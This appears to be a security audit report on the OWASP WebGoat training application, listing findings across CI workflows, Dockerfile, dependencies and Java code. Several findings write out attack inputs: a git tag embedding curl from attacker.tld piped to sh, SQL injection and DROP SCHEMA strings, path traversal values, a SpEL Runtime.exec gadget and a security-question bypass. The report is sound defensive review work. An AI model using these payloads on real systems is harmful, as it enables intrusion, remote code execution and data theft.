
## .github/workflows/build.yml

### [MEDIUM] Third-party GitHub Actions pinned to mutable tags instead of commit SHAs
- **File**: `.github/workflows/build.yml:19`
- **CWE**: CWE-829 (Inclusion of Functionality from Untrusted Control Sphere)
- **Evidence**:
```yaml
              -   name: Checkout git repository
                  uses: actions/checkout@v7
              -   name: Setup python
                  uses: actions/setup-python@v7
...
              -   name: Pre-commit checks
                  uses: pre-commit/action@v3.0.1
              -   name: pre-commit-c-lite
                  uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: Every action is referenced by a mutable tag (`@v7`, `@v3.0.1`, `@v1.2.0`) rather than a full commit SHA. Tags can be re-pointed at any commit by the upstream owner (or by an attacker who compromises the upstream repository/token). Because these actions execute with the workflow's `GITHUB_TOKEN` and run inside the build job, a hijacked tag results in arbitrary code execution in CI: the attacker can read the token, tamper with the checked-out repository, or exfiltrate any credentials present in the runner environment. The same applies to the local composite action at lines 25 and 43, whose content is taken from the checked-out (attacker-influenced) tree. Pinning to immutable SHAs (e.g. `actions/checkout@<40-hex-sha> # v4.2.2`) removes the tag-hijack vector.

### [MEDIUM] Untrusted pull-request code executed in the CI job with no `permissions` hardening
- **File**: `.github/workflows/build.yml:2`
- **CWE**: CWE-94 (Improper Control of Generation of Code / Code Injection) / CWE-862 (Missing Authorization)
- **Evidence**:
```yaml
on:
    pull_request:
        paths-ignore:
            - '.txt'
            - 'LICENSE'
            - 'docs/**'
        branches: [ main ]
...
      build:
        runs-on: ${{ matrix.os }}
        needs: [ pre-commit ]
        strategy:
          fail-fast: true
          matrix:
              os: [ windows-latest, ubuntu-latest, macos-15-intel ]
        steps:
          -   uses: actions/checkout@v7
          -   name: Set up JDK
              uses: ./.github/actions/java-setup
```
- **Explanation**: The workflow is triggered by `pull_request` and then executes code that is fully controlled by the PR author: the local composite action `./.github/actions/java-setup` (resolved from the PR merge ref, so the PR can rewrite its `run:` steps), the `pre-commit/action` and `pre-commit-ci/lite-action` steps (which execute the hooks listed in the PR-supplied `.pre-commit-config.yaml`), and `mvn verify` (which executes the PR-supplied `pom.xml`, including arbitrary Maven plugins and `exec-maven-plugin` goals). An attacker who opens a PR can therefore run arbitrary commands on the GitHub-hosted runner. This is normally contained only by the implicit restrictions of the `pull_request` event (read-only token, no secrets for forks) — none of which are enforced explicitly here, so the safety depends entirely on repository/org defaults and on the PR being from a fork. Adding an explicit `permissions: contents: read` block (see next finding) and isolating PR builds makes the exposure explicit and bounded.

### [MEDIUM] No explicit `permissions` block — workflow inherits the repository default token scopes
- **File**: `.github/workflows/build.yml:13`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```yaml
jobs:
    pre-commit:
        name: Pre-commit check
        runs-on: ubuntu-latest
        steps:
```
- **Explanation**: The workflow never declares `permissions:`, so the `GITHUB_TOKEN` is issued with the repository/organization default permission set, which in many organizations is `contents: write` (and sometimes `packages: write`, `pull-requests: write`, `id-token: write`). Because this token is available to every step — including the PR-controlled local composite action, the pre-commit hooks and the Maven build described above — a malicious PR can use the over-privileged token to push commits, create releases, publish packages, or comment on PRs. Declaring `permissions: contents: read` at the workflow (or job) level removes the excess privilege.

### [LOW] Maven dependency cache populated by untrusted PR builds (cache poisoning)
- **File**: `.github/workflows/build.yml:43`
- **CWE**: CWE-349 (Acceptance of Extraneous Untrusted Data With Trust)
- **Evidence**:
```yaml
          -   name: Set up JDK
              uses: ./.github/actions/java-setup
              with:
                  cache: 'maven'
          -   name: Build with Maven
              run: mvn --no-transfer-progress verify
```
- **Explanation**: `setup-java` with `cache: 'maven'` restores/saves the `~/.m2` repository cache around a build whose content is controlled by the PR. A PR can modify the local `java-setup` action or the `pom.xml` to plant a tampered artifact (e.g. a modified dependency JAR or a poisoned `settings.xml`/plugin) into the shared Maven cache. GitHub's cache scoping limits cross-branch reuse, but the cache is still shared across all matrix OS jobs and all PRs touching the same key, and any cache entry created on `main` is readable by PRs — so a PR can both read trusted build artifacts and attempt to influence later builds. Running PR builds with caching disabled (as the `pre-commit` job already does with `cache: ""`) or with a PR-scoped cache key avoids the poisoning path.

## .github/workflows/release.yml

## Security Review: `.github/workflows/release.yml`

### [HIGH] Script injection via unsanitized `github.ref_name` interpolated into shell `run:` blocks
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```yaml
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
        - name: Build with Maven
          run: |
            mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: `${{ github.ref_name }}` is substituted by the Actions runner *before* the shell parses the script, so the tag name becomes executable shell source. Git ref names forbid only space, `~ ^ : ? * [ \`, control characters and `..`/`@{`; characters such as `$`, `(`, `)`, backtick, `;`, `|`, `&` and quotes are perfectly legal in a tag. A tag such as `v1.0.0$(curl -s https://attacker.tld/p|sh)` matches the `v*` trigger filter and is injected verbatim into the `run:` block, executing arbitrary commands on the runner. The runner holds `secrets.GITHUB_TOKEN` with `contents: write` and the `DOCKERHUB_USERNAME` / `DOCKERHUB_TOKEN` secrets used in the later login/push steps, so this yields CI RCE, repository write access, and the ability to publish attacker-controlled `webgoat/webgoat:latest` images to Docker Hub (supply-chain compromise of every downstream user). The same pattern is repeated at line 117 (`commit_message: "chore: back to snapshot after ${{ github.ref_name }}"`) and line 124 (`title:`), where the untrusted ref name is passed as an input to third-party actions that build shell commands from it. The value must be passed through an environment variable and quoted (e.g. `env: TAG: ${{ github.ref_name }}` then `"$TAG"`), or validated against a strict regex such as `^v[0-9]+\.[0-9]+(\.[0-9]+)?(-[A-Za-z0-9.]+)?$`.

### [MEDIUM] Third-party actions pinned to mutable tags while holding write-scoped `GITHUB_TOKEN`
- **File**: `.github/workflows/release.yml:113`
- **CWE**: CWE-829
- **Evidence**:
```yaml
        - name: Push the changes to new branch
          uses: devops-infra/action-commit-push@v1.5.0
          with:
              github_token: "${{ secrets.GITHUB_TOKEN }}"
...
        - name: Create PR
          uses: devops-infra/action-pull-request@v1.4.0
          with:
              github_token: "${{ secrets.GITHUB_TOKEN }}"
```
- **Explanation**: `devops-infra/action-commit-push` and `devops-infra/action-pull-request` are non-official actions referenced by a movable Git tag (`v1.5.0`, `v1.4.0`) rather than an immutable commit SHA. Anyone who compromises the upstream action repository (or who obtains the ability to move the tag) can silently republish malicious code that executes in this job, where `permissions: contents: write` and `pull-requests: write` are granted and the `GITHUB_TOKEN` is handed to the action. The result is arbitrary code execution with repository write access (branch push + PR creation) and, in the `release` job, Docker Hub publishing rights. All third-party actions in this workflow (`softprops/action-gh-release@v3`, `docker/*`) should be pinned to full commit SHAs.

### [LOW] Release artifacts are built with tests disabled
- **File**: `.github/workflows/release.yml:31`
- **CWE**: CWE-693
- **Evidence**:
```yaml
            mvn --no-transfer-progress install -DskipTests
```
- **Explanation**: The release pipeline builds and publishes the production JAR and Docker images with the entire test suite skipped, so security regression tests (e.g. those covering the intentionally vulnerable endpoints WebGoat ships) provide no gate on what is published. A change that weakens a control can therefore be shipped to `webgoat/webgoat:latest` without any verification. Enabling the test phase (or at least a dedicated security-test profile) in the release build reduces this risk.

## Dockerfile

### [MEDIUM] Actuator management endpoints exposed on all network interfaces
- **File**: `Dockerfile:37`
- **CWE**: CWE-668 / CWE-200
- **Evidence**:
```
ENTRYPOINT [ "java", \
    ...
    "-Drunning.in.docker=true", \
    "-jar", "webgoat.jar", "--server.address=0.0.0.0" ]
```
- **Explanation**: The container binds the Spring Boot application (and its Actuator management endpoints, which WebGoat exposes on the same HTTP port — the healthcheck itself queries `http://localhost:8080/WebGoat/actuator/health`) to `0.0.0.0` instead of loopback. Once the container is published (`-p 8080:8080`), every Actuator endpoint reachable on the app port (`/WebGoat/actuator/env`, `/heapdump`, `/threaddump`, `/beans`, `/configprops`, `/mappings`) becomes reachable from outside the container. These endpoints disclose environment variables (potentially credentials/secrets), full JVM heap contents (session tokens, in-memory user data, lesson state), and internal routing configuration, giving an unauthenticated attacker information disclosure and material for further attacks. Management endpoints should be bound to a separate, loopback-only/management port or restricted via `management.server.port`/`management.endpoints.web.exposure.include`.

### [LOW] Broad `--add-opens` flags defeat Java module encapsulation
- **File**: `Dockerfile:25-35`
- **CWE**: CWE-693
- **Evidence**:
```
    "--add-opens", "java.base/java.lang=ALL-UNNAMED", \
    "--add-opens", "java.base/java.util=ALL-UNNAMED", \
    "--add-opens", "java.base/java.lang.reflect=ALL-UNNAMED", \
    "--add-opens", "java.base/java.text=ALL-UNNAMED", \
    "--add-opens", "java.desktop/java.beans=ALL-UNNAMED", \
    "--add-opens", "java.desktop/java.awt.font=ALL-UNNAMED", \
    "--add-opens", "java.base/sun.nio.ch=ALL-UNNAMED", \
    "--add-opens", "java.base/java.io=ALL-UNNAMED", \
```
- **Explanation**: These flags open internal JDK packages to deep reflection for any code running in the JVM. In an application that intentionally executes attacker-supplied payloads (WebGoat lessons compile and run user-provided Java/JS code, and several lessons involve deserialization and expression evaluation), removing the module access restrictions removes a defence-in-depth barrier: a malicious payload can use `setAccessible(true)` on JDK internals to reach private fields, disable security checks, or bypass restrictions that would otherwise apply. Any RCE/deserialization foothold in the app is easier to weaponise because the sandboxing normally provided by the module system is explicitly disabled.

### [LOW] Base image referenced by mutable tag (supply-chain integrity)
- **File**: `Dockerfile:2`
- **CWE**: CWE-1104 / CWE-494
- **Evidence**:
```
FROM docker.io/eclipse-temurin:25-jdk-noble
```
- **Explanation**: The build depends on a floating tag rather than an immutable digest. The contents of `eclipse-temurin:25-jdk-noble` can be re-pushed at any time by the registry publisher or by an attacker who compromises the upstream repository/tag, silently changing the JDK binaries that the application is built and run against (e.g. a backdoored `java` binary). Pinning by digest (`eclipse-temurin@sha256:...`) removes this risk and makes the build reproducible.

## pom.xml

### [HIGH] Use of vulnerable XStream 1.4.5 (insecure deserialization / RCE)
- **File**: `pom.xml:112` (property) and `pom.xml:333-336` (dependency)
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```xml
<xstream.version>1.4.5</xstream.version>
...
    <dependency>
      <groupId>com.thoughtworks.xstream</groupId>
      <artifactId>xstream</artifactId>
    </dependency>
```
- **Explanation**: XStream is pinned to 1.4.5, which is affected by a long series of publicly disclosed remote-code-execution vulnerabilities, e.g. CVE-2020-26217 (fixed 1.4.10), CVE-2021-21341 … CVE-2021-21351 (fixed 1.4.16), CVE-2021-29505/29506/29507 (fixed 1.4.14), CVE-2021-39139 … CVE-2021-39154 (fixed 1.4.19) and CVE-2022-41966 (fixed 1.4.20). All of these exploit XStream's default `allowTypes`/converter behaviour to instantiate arbitrary classes (e.g. `java.lang.ProcessBuilder`, `javax.script.ScriptEngineManager`, JNDI/`ProcessBuilder` gadgets) when an attacker-controlled XML payload is deserialized. Any lesson or code path that unmarshals user-supplied XML with this XStream instance is therefore exploitable for arbitrary code execution (and thus full host compromise) unless the `XStream` instance is explicitly hardened with an allow-list (`XStream.setupDefaultSecurity()` + `addPermission()`/`allowTypes()`), which is not enforced by the build. The dependency should be upgraded to a current release (1.4.21+ / 2.x) or, better, the lesson should use a sandboxed/allow-listed XStream configuration.

### [MEDIUM] Vulnerable JAXB implementation (jaxb-api 2.3.1) enabling XXE
- **File**: `pom.xml:79` (property) and `pom.xml:254-258` (dependency)
- **CWE**: CWE-611 (Improper Restriction of XML External Entity Reference)
- **Evidence**:
```xml
<jaxb.version>2.3.1</jaxb.version>
...
    <dependency>
      <groupId>javax.xml.bind</groupId>
      <artifactId>jaxb-api</artifactId>
      <version>${jaxb.version}</version>
    </dependency>
```
- **Explanation**: `javax.xml.bind:jaxb-api` 2.3.1 is affected by CVE-2020-15289 (XXE / external entity processing in JAXB RI unmarshalling, fixed in 2.3.3); the same old `jaxb-api` is also dragged in transitively by `io.jsonwebtoken:jjwt:0.9.1`. Any controller/lesson that unmarshals attacker-controlled XML through JAXB with the default `SAXParserFactory`/`DocumentBuilderFactory` settings can be forced to resolve external entities, allowing local file disclosure (e.g. `/etc/passwd`, application secrets) and SSRF against internal hosts. The dependency should be pinned to 2.3.3+ (or the Jakarta JAXB 4.x equivalents already present in the build) and the underlying XML parsers configured with `FEATURE_SECURE_PROCESSING`, `disallow-doctype-decl`, and external entity resolvers disabled.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] Insecure deserialization with command execution in `readObject`
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502
- **Evidence**:
```java
  private void readObject(ObjectInputStream stream) throws Exception {
    // unserialize data so taskName and taskAction are available
    stream.defaultReadObject();
    ...
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class implements a custom `readObject` that executes attacker-controlled data during deserialization. Any endpoint that deserializes untrusted data (e.g. a session object, an HTTP body, a cookie, a stored task) allows an attacker to craft a serialized `VulnerableTaskHolder` payload whose `taskAction` field is fully controlled. The only "validation" is a prefix check (`sleep`/`ping`) and a length limit of 21 characters, and the freshness check (`requestedExecutionTime`) is performed *after* `defaultReadObject()` on attacker-supplied data, so it can simply be set to a timestamp within the last 10 minutes to pass. The deserialization itself triggers `Runtime.getRuntime().exec(...)`, giving remote code execution on the server (or at minimum arbitrary process spawn / outbound network activity via `ping`), without any authentication of the serialized stream (no `ObjectInputFilter`, no signature/HMAC verification, no allow-list of classes).

### [HIGH] OS command injection / unvalidated process execution of deserialized data
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-78
- **Evidence**:
```java
        Process p = Runtime.getRuntime().exec(taskAction);
        BufferedReader in = new BufferedReader(new InputStreamReader(p.getInputStream()));
        String line = null;
        while ((line = in.readLine()) != null) {
          log.info(line);
        }
```
- **Explanation**: The `taskAction` string is passed verbatim to `Runtime.exec(String)`, which tokenizes on whitespace and executes the first token as a program with the rest as arguments — no shell is involved, so classic `;`/`|` injection is blocked, but the attacker still controls the program and its arguments. With the 21-character budget, an attacker can run e.g. `ping -c1 127.0.0.1` (or any binary named `ping`/`sleep` earlier on `PATH`), and the process output is written to the application log, turning the deserialization gadget into a blind command-execution and data-exfiltration primitive (e.g. DNS/HTTP callbacks to attacker-controlled hosts). Combined with the deserialization flaw above, this yields remote command execution on the host. The fix is to never execute data derived from deserialization and to restrict/validate `ObjectInputStream` with a `java.io.ObjectInputFilter` allow-list plus integrity protection of the serialized data.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

### [MEDIUM] Thymeleaf SpringEL compiler enabled, bypassing the default SpEL sandbox
- **File**: `src/main/java/org/owasp/webgoat/container/MvcConfiguration.java:141`
- **CWE**: CWE-94 (Improper Control of Generation of Code / Code Injection)
- **Evidence**:
```java
    SpringTemplateEngine engine = new SpringTemplateEngine();
    engine.setEnableSpringELCompiler(true);
    engine.addDialect(new SpringSecurityDialect());
```
- **Explanation**: Since Thymeleaf 3.1 the SpringEL compiler is **disabled by default** precisely because compiled SpEL expressions are not evaluated through the restricted `StandardEvaluationContext` that `SpringStandardDialect` applies to interpreted SpEL. The restricted context blocks type references (`T(...)`), constructor calls and static-method invocation, which is what keeps a template expression from turning into arbitrary code execution. Turning the compiler back on (`setEnableSpringELCompiler(true)`) restores the unrestricted evaluation semantics, so any expression that ends up containing attacker-influenced data becomes an RCE primitive, e.g. `T(java.lang.Runtime).getRuntime().exec(...)`, `T(java.lang.ProcessBuilder)...`, or file reads via `T(java.nio.file.Files)`. This engine is the one used to render all WebGoat pages and lesson fragments (including the dynamically loaded lesson templates resolved by the other resolvers in this class), so the blast radius is the whole application. Recommendation: leave the compiler disabled (remove the call) and, if compiled expressions are required, ensure no request/session data is ever concatenated into a `th:*` expression.

### [LOW] Unvalidated classpath resource loading in the lesson template resolver (path traversal / arbitrary classpath disclosure)
- **File**: `src/main/java/org/owasp/webgoat/container/MvcConfiguration.java:86`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
              try (var is =
                  resourceLoader.getResource("classpath:" + resourceName).getInputStream()) {
                return new StringTemplateResource(
                    new String(is.readAllBytes(), StandardCharsets.UTF_8));
              } catch (IOException e) {
                return null;
              }
```
- **Explanation**: This resolver is registered with an empty prefix/suffix, so *any* template name that reaches it is resolved directly against the classpath root, and the name is concatenated into the `classpath:` location with no normalization or validation. `resourceName` is the template name used by `th:include`/`th:replace`/`th:insert`; if any template (or extension/plugin template) uses a dynamic value for the include path, an attacker can supply values such as `../../application.properties` or `../../META-INF/MANIFEST.MF`. Because the resolved content is read and returned as a template resource, the attacker-controlled file contents are rendered back to the client, disclosing configuration files, credentials and other secrets stored on the classpath; with the SpEL compiler enabled as described above, the same mechanism can also be used to inject executable expressions. Recommendation: restrict the resolver to a fixed prefix (e.g. `classpath:/lessons/`) and reject template names containing `..`, `/` prefixes or other path separators before resolving them.

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Passwords verified with NoOpPasswordEncoder (plaintext storage/comparison)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96`
- **CWE**: CWE-256 (Plaintext Storage of a Password) / CWE-261 (Weak Encoding for Password)
- **Evidence**:
```java
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: `NoOpPasswordEncoder` performs a raw string comparison of the submitted password against the value stored in the `UserDetailsService`. This means user credentials are persisted (and any password reset/registration flow that writes them) in cleartext, and the comparison is not constant-time. Any database dump, backup, log leak, or SQL injection elsewhere in the application immediately yields every user's credentials, which can then be replayed against the form login, the OAuth2/OIDC provider, or any other service reusing the same credentials (credential stuffing / lateral movement). A `BCryptPasswordEncoder`/`DelegatingPasswordEncoder` must be used instead.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: Disabling CSRF tokens removes the only server-side defence against cross-site request forgery for the entire application. A victim who is logged in (or has an ambient session cookie) can be made to submit state-changing requests to any authenticated endpoint — e.g. `POST /service/admin/**` (user/role administration), registration, lesson progress changes, or any `POST`/`PUT`/`DELETE` handler — simply by visiting an attacker-controlled page containing an auto-submitting form or `fetch()` call. Because the session cookie is sent automatically by the browser and no token is validated, the attacker does not need the victim's password. This also enables CSRF-based attacks against the OAuth2 login flow. CSRF should be enabled with `CookieCsrfTokenRepository.withHttpOnlyFalse()` (or a session repository) and the login POST endpoint exempted.

### [MEDIUM] All Spring Boot Actuator endpoints exposed to anonymous users
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-215 (Insertion of Sensitive Information Into Debugging Code) / CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```java
                      .requestMatchers(
                          "/favicon.ico",
                          ...
                          "/actuator/**")
                      .permitAll()
```
- **Explanation**: `permitAll()` on `/actuator/**` makes the whole management surface reachable without authentication. Typical actuator endpoints expose `/actuator/env` (property values, including DB credentials, OAuth client secrets and mail credentials), `/actuator/configprops`, `/actuator/beans`, `/actuator/heapdump` (a full memory dump containing session tokens and secrets), `/actuator/mappings` (full URL/route inventory useful for further attacks) and `/actuator/loggers` (writable → log level manipulation, and in some versions log forging). If `management.endpoints.web.exposure.include=*` or `*` is set (common in this kind of setup), an anonymous attacker can dump the heap and steal live `JSESSIONID` values, effectively hijacking every authenticated session. Actuator should be restricted to a dedicated management port bound to localhost, or protected by `hasAuthority("WEBGOAT_ADMIN")`.

### [MEDIUM] Unauthenticated write access to the mail endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50`
- **CWE**: CWE-306 (Missing Authentication for Critical Function) / CWE-862 (Missing Authorization)
- **Evidence**:
```java
                      .requestMatchers(HttpMethod.POST, "/mail")
                      .permitAll()
```
- **Explanation**: Granting anonymous `POST` access to `/mail` means any internet host can inject arbitrary messages into the application's mail store, typically specifying the recipient address/username in the request body or parameters. If the handler resolves the target mailbox from client-supplied data, an attacker can spoof mail to *other* users (including administrators), enabling phishing/mail-borne XSS or social-engineering of privileged users, and can flood the mailbox to cause denial of service. The endpoint should authenticate the caller (e.g. HTTP Basic with a shared secret validated server-side, or a signed token) and must not trust a client-supplied recipient without authorization checks.

### [MEDIUM] All HTTP security response headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693 (Protection Mechanism Failure) / CWE-1021 (Improper Restriction of Rendered UI Layers)
- **Evidence**:
```java
          .headers(headers -> headers.disable())
```
- **Explanation**: `headers.disable()` removes Spring Security's default hardening headers: `X-Content-Type-Options: nosniff`, `X-Frame-Options: DENY` (clickjacking), `Cache-Control` on protected responses, `Strict-Transport-Security` (downgrade to HTTP), and the default Content-Security-Policy. The application therefore becomes vulnerable to MIME-sniffing attacks, clickjacking of administrative actions (framing the admin console in an invisible iframe and tricking a logged-in admin into clicking), and cache poisoning of authenticated pages on shared machines. Instead of disabling headers, configure them explicitly (`frameOptions`, `contentTypeOptions`, `httpStrictTransportSecurity`, `contentSecurityPolicy`).

### [LOW] OAuth2/OIDC login success URL not forced
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:65`
- **CWE**: CWE-601 (URL Redirection to Untrusted Site) — related CWE-384 (Session Fixation)
- **Evidence**:
```java
          .oauth2Login(
              oidc -> {
                oidc.defaultSuccessUrl("/login-oauth.mvc");
                oidc.loginPage("/login");
              })
```
- **Explanation**: Unlike `formLogin(... .defaultSuccessUrl("/welcome.mvc", true))`, the OAuth2 login uses the non-forced variant, so Spring may honour a `redirect_uri`/`target`/`continue` request parameter and redirect the user to an attacker-controlled external URL after a successful OIDC authentication (open redirect usable for phishing or for stealing the authorization code). The `true` flag (always use the configured URL) should be passed here as well.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [MEDIUM] Broken access control: `DELETE /mail` wipes every user's mailbox
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-284 (Improper Access Control) / CWE-862 (Missing Authorization)
- **Evidence**:
```java
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The delete handler ignores the `Authentication` principal entirely and calls `mailboxRepository.deleteAll()`, which removes every row in the mailbox table — not just the mail addressed to the caller. Any authenticated (or even unauthenticated, depending on the filter chain) user can issue `DELETE /mail` and destroy every other user's received mail, including lesson-critical messages (e.g. the reset/verification mails used by the XSS, IDOR, or JWT lessons). This is a cross-user denial of service and data-destruction issue; the operation should be scoped to the caller's own recipient, e.g. `mailboxRepository.deleteByRecipient(username)`.

### [MEDIUM] Missing authorization lets any user send (spoof) mail to arbitrary recipients
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-284 (Improper Access Control) / CWE-345 (Insufficient Verification of Data Authenticity)
- **Evidence**:
```java
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
    // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The request body is bound directly to the persisted `Email` entity and no field is forced to be server-controlled except `time`. The attacker-supplied `recipient` is trusted, so any user can post `{"recipient":"victim","subject":"...","content":"..."}` and inject mail into another user's mailbox, impersonating the WebGoat server or another user (mail spoofing). Because the mailbox is rendered in the application's own UI, attacker-controlled `subject`/`content` values are stored and later displayed to the victim; if the `mailbox` Thymeleaf template renders these with `th:utext` (as is common in this lesson family, to demonstrate XSS), this becomes a stored XSS against another user. At minimum the endpoint must not allow a client to choose an arbitrary recipient, and the sender identity should be derived from the `Authentication` principal rather than the request body.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection via string concatenation in schema creation
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
    private void createLessonsForUser(WebGoatUser webGoatUser) {
      jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
      flywayLessons.apply(webGoatUser.getUsername()).migrate();
    }
```
- **Explanation**: The username is concatenated directly into a raw SQL statement executed through `JdbcTemplate.execute(String)`, with no parameterization or validation. The only quoting applied is a literal double quote, which the attacker fully controls. A user registering with a username such as `a" authorization dba; DROP SCHEMA public; --` (or `a"; DROP TABLE webgoat_users; --`) breaks out of the quoted identifier and injects arbitrary SQL, executed with the privileges of the application's database connection. This allows destruction of schemas/tables (denial of service), exfiltration via injected statements (e.g. `CREATE SCHEMA ... AS SELECT ...` or data-modifying statements), or manipulation of other users' data. The fix is to use a `PreparedStatement`/parameterized DDL (e.g. `CREATE SCHEMA ?`) or, at minimum, strictly validate the username against an allow-list pattern before use.

### [MEDIUM] User passwords stored in plain text (no hashing)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:47`
- **CWE**: CWE-256
- **Evidence**:
```java
      var webGoatUser = userRepository.save(new WebGoatUser(username, password));
```
```java
      userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: The password is persisted exactly as received, and the Javadoc confirms this is because WebGoat uses `NoOpPasswordEncoder`. Storing reversible/plain-text credentials means that any read access to the database (SQL injection as above, a leaked backup, an exposed H2 console, or a compromised host) immediately discloses every user's password, enabling account takeover and credential-reuse attacks against external systems. Passwords should be stored with a one-way adaptive hash (bcrypt/scrypt/Argon2/PBKDF2) with a per-user salt, and compared with `PasswordEncoder.matches()`.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Broken access control: account verification bypass via unchecked question keys and ignored userId
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-287 (Improper Authentication) / CWE-863 (Incorrect Authorization)
- **Evidence**:
```java
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    // short circuit if no questions are submitted
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
  }
```
- **Explanation**: Two independent flaws combine into a complete authentication bypass:

1. **Fail-open key checks.** Each answer is only validated when the corresponding key is *present* (`containsKey(...) && !...equals(...)`). The only gate is the map-size check, which merely requires the submitted map to contain as many entries as the store (2). An attacker therefore submits two arbitrary keys with arbitrary values, e.g. `{"secQuestion2": "x", "secQuestion3": "y"}`. The size check passes (2 == 2), `containsKey("secQuestion0")` and `containsKey("secQuestion1")` are both `false`, so neither rejection branch executes and the method falls through to `return true` — verification succeeds without knowing any security question answer. (Submitting `{"secQuestion0": "wrong", "secQuestion1": "wrong"}` correctly fails, but any other key names bypass it entirely.)

2. **The `userId` parameter is ignored.** The method always compares against `secQuestionStore.get(verifyUserId)` (the hard-coded user id `1223445`) and never looks at the `userId` argument. Consequently, a verification request for *any* account is validated against the single hard-coded user's questions, so an attacker can satisfy verification for arbitrary/other user accounts (or for the account under attack) using the bypass above.

Impact: full account-verification bypass, enabling takeover of accounts protected by security questions (the lesson's goal is to demonstrate exactly this). Note that `didUserLikelylCheat` is only a "cheat detector" hint helper and does not prevent the bypass.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection via concatenated `password_login` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
        PreparedStatement statement =
            connection.prepareStatement(
                "select password from challenge_users where userid = '"
                    + username_login
                    + "' and password = '"
                    + password_login
                    + "'");
        ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: The SQL statement is built by string concatenation of user-supplied request parameters instead of using bind variables, even though a `PreparedStatement` is used (the placeholders are never used, so the driver performs no escaping). The `username_login` value is partially constrained by the `"Larry".equals(username_login)` check, but `password_login` is fully attacker-controlled and is injected verbatim into the `password = '...'` clause. An attacker can submit a password such as `' or '1'='1` (or `' OR 1=1 -- `) so the resulting query becomes `select password from challenge_users where userid = 'Larry' and password = '' or '1'='1'`, which always returns a row and makes the endpoint report `success(this).feedback("challenge.solved")`. This is a full authentication bypass of the challenge login, and in a non-lab context allows arbitrary query manipulation (data exfiltration via UNION-based payloads, boolean/time-based blind extraction of other rows, and potentially stacked statements depending on the JDBC driver configuration). The fix is to use real parameter binding, e.g. `connection.prepareStatement("select password from challenge_users where userid = ? and password = ?")` with `statement.setString(1, username_login)` and `statement.setString(2, password_login)`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

